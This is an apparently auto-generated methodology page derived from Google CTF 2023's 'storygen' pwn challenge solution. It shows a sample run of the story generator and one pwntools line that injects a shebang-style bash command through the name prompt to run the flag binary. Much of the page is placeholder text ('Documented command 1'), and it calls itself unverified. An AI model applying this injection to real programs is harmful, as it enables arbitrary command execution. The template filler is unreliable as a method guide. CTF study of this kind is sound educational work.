# Google CTF 2023 - pwn: storygen writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-15FB83FA792A510E`
> Repository: google/google-ctf
> Original path: 2023/quals/pwn-storygen/solution/README.md
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2023/quals/pwn-storygen/solution/README.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2023
**Difficulty:** 

## Description

Public 2023 write-up for Google CTF 2023 - pwn: storygen writeup.

## Concept

Public 2023 write-up for Google CTF 2023 - pwn: storygen writeup.

## Objective

Reproduce the documented solution for Google CTF 2023 - pwn: storygen writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, pwntools, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Welcome to a story generator.
Answer a few questions to get started.

What's your name?
> Adam
Where are you from?
> US
Do you want to hear the personalized, procedurally-generated story?
> yes

Adam came from US. They always liked living there.
They had 3 pets:
- a cat named Luna
- a cat named Bella
- a dog named Luna

Well, I'm not a good writer, you can write the rest... Hope this is a good starting point!
If not, try running the script again.

Do you want to hear the personalized, procedurally-generated story?
> no
Bye!

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** r.sendline('!/usr/bin/env -S bash -c "/get_flag Give flag please" \\\nwherever\nyes\nno\n')

## Source

- Repository: `google/google-ctf`
- Path: `2023/quals/pwn-storygen/solution/README.md`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2023/quals/pwn-storygen/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
